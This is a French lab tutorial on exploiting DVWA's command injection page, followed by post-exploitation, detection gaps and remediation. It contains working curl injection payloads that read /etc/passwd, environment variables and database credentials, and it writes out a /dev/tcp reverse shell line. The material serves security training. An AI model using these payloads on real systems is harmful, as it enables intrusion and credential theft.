# Tuto — DVWA : de l'injection de commandes à la post-exploitation

**Cible :** DVWA `http://10.10.20.10` · **Depuis :** Kali (`make shell`)
**Niveau de sécurité DVWA :** `low` (réglé par `DEFAULT_SECURITY_LEVEL=low` dans le compose)

Ce tuto suit un fil rouge réaliste : on trouve une entrée, on exécute des
commandes sur la cible, puis on explore ce qu'on peut faire une fois « dedans »
(post-exploitation). On termine par ce que la défense **voit** et **ne voit pas**,
ce qui justifie le module Falco qui suit.

---

## 1. Prérequis

- Le lab tourne (`make up`), les 3 cibles sont `Up` (`make ps`).
- Tu es dans Kali : `make shell`.
- DVWA utilise des cookies de session. On va donc d'abord récupérer un cookie
  authentifié, car le formulaire vulnérable est derrière le login.

### Récupérer une session DVWA (une fois)

DVWA demande un login (`admin` / `password`) et un jeton anti-CSRF. Le script
ci-dessous se connecte et garde les cookies dans `/tmp/dvwa.cookies` :

```bash
URL=http://10.10.20.10

# 1) page de login -> on extrait le user_token (anti-CSRF) et le cookie de session
token=$(curl -s -c /tmp/dvwa.cookies "$URL/login.php" \
  | grep -oP "user_token' value='\K[0-9a-f]+")

# 2) on poste les identifiants avec ce token
curl -s -b /tmp/dvwa.cookies -c /tmp/dvwa.cookies \
  --data "username=admin&password=password&user_token=$token&Login=Login" \
  "$URL/login.php" -o /dev/null

echo "Cookie récupéré :" && cat /tmp/dvwa.cookies
```

> **Pourquoi ce détour ?** En vrai, une appli protège ses pages par une session.
> Automatiser le login (cookie + token CSRF) est une compétence de base : les
> mêmes idées servent avec `hydra`, `ffuf` ou un script Python.

---

## 2. La vulnérabilité : page « Command Injection »

La page `vulnerabilities/exec/` demande une adresse IP et exécute un `ping`
dessus côté serveur. En niveau `low`, l'entrée n'est **pas filtrée** : le code
PHP fait en substance `ping -c 4 $ip`. Tout ce qu'on ajoute après un
séparateur de commande (`;`, `|`, `&&`) est exécuté par le serveur.

### Test de base : prouver l'exécution

```bash
URL=http://10.10.20.10

inject() {   # $1 = charge à injecter après le ';'
  curl -s -b /tmp/dvwa.cookies \
    --data-urlencode "ip=127.0.0.1; $1" \
    --data "Submit=Submit" \
    "$URL/vulnerabilities/exec/" \
  | sed -n '/<pre>/,/<\/pre>/p' | sed 's/<[^>]*>//g'
}

inject "id"              # qui suis-je côté serveur ?
inject "uname -a"        # quel noyau / conteneur ?
inject "cat /etc/passwd" # les comptes du conteneur
```

Tu devrais voir la sortie de `id` (ex. `uid=33(www-data)`) juste après les
lignes du `ping`. **C'est la preuve que le serveur exécute tes commandes.**

> **Ce qui se passe :** `ip=127.0.0.1; id` devient `ping -c 4 127.0.0.1; id`.
> Le `;` enchaîne une deuxième commande. C'est MITRE **T1059** (interpréteur de
> commandes) via une faille d'injection **T1190**.

---

## 3. Post-exploitation : explorer depuis « l'intérieur »

Une fois l'exécution de commandes obtenue, on cartographie le terrain. Chaque
commande reste passée via `inject` :

```bash
inject "pwd; ls -la"                 # où suis-je, que puis-je lire ?
inject "env"                         # variables d'env (parfois des secrets)
inject "ps aux"                      # processus du conteneur
inject "cat /var/www/html/config/config.inc.php | grep -i db_"  # creds BDD DVWA
```

La dernière ligne révèle souvent les identifiants de la base MariaDB, codés en
dur dans la config de l'appli : c'est le pivot classique **appli → base de
données** (MITRE **T1552.001**, secrets dans des fichiers).

### Pourquoi pas de reverse shell vers Kali ?

Le réflexe suivant serait d'ouvrir un *reverse shell* :
`inject "bash -i >& /dev/tcp/10.10.10.10/4444 0>&1"`. **Ça ne marchera pas**, et
c'est voulu : le routeur n'autorise le trafic que dans le sens
`attaque → cibles`. Une cible compromise ne peut pas ouvrir de connexion vers
l'attaquant (voir le pare-feu dans `network/router/entrypoint.sh`).

👉 C'est une **propriété défensive** du lab : la segmentation casse le canal de
retour. Dans un vrai réseau, c'est exactement ce qu'on cherche à obtenir avec
une politique de sortie (egress filtering). Ici, on continue à piloter la cible
« en aveugle » via le webshell HTTP, ce qui suffit pour la suite.

---

## 4. Ce que la défense voit (et ne voit pas)

Ouvre Grafana → **Explore → Loki**.

**Vu — les accès HTTP (Apache de DVWA) :**

```logql
{job="docker", service="dvwa"} |= "exec"
```

Tu retrouves chaque requête POST vers `/vulnerabilities/exec/`. Mais le **corps**
de la requête (donc ta charge `; id`) n'apparaît pas dans un access log classique.

**Angle mort — le réseau :** Suricata écoute côté attaque, mais l'injection est
du HTTP POST tout à fait ordinaire. Aucune des 14 règles actuelles ne la lève :

```logql
{job="suricata", event_type="alert"} | json | dest_ip="10.10.20.10"
```

👉 **C'est tout l'enjeu du module 1 :** l'IDS réseau ne voit pas *l'exécution
d'une commande dans le conteneur*. Pour ça il faut une **détection hôte** qui
observe les appels système — c'est le rôle de **Falco** (fiche suivante). Falco
lèvera une alerte dès qu'un shell (`id`, `cat`, `uname`) est lancé par le
processus du serveur web.

---

## 5. Remédiation

| Faille | Correctif |
|---|---|
| Entrée passée au shell | Ne jamais concaténer une entrée dans une commande. En PHP : `escapeshellarg()` / `escapeshellcmd()`, ou mieux une API qui ne lance pas de shell. |
| `ping` lancé par le serveur web | Valider le format (regex IP stricte) avant tout appel. |
| Identifiants BDD en clair dans un fichier | Variables d'environnement / coffre de secrets, et compte BDD au privilège minimal. |
| Processus web trop permissif | Conteneur en lecture seule, utilisateur non-root, pas d'outils (`bash`, `nc`) dans l'image de prod. |

Pour **voir** l'effet d'un durcissement : passe DVWA en sécurité `high`
(menu *DVWA Security*) et rejoue le `inject "id"` : le `;` est filtré, la sortie
ne contient plus que le `ping`.

---

**Suite :** [Détection hôte avec Falco](../falco.md) — on attrape l'injection
de commandes au niveau des appels système, là où l'IDS réseau est aveugle.
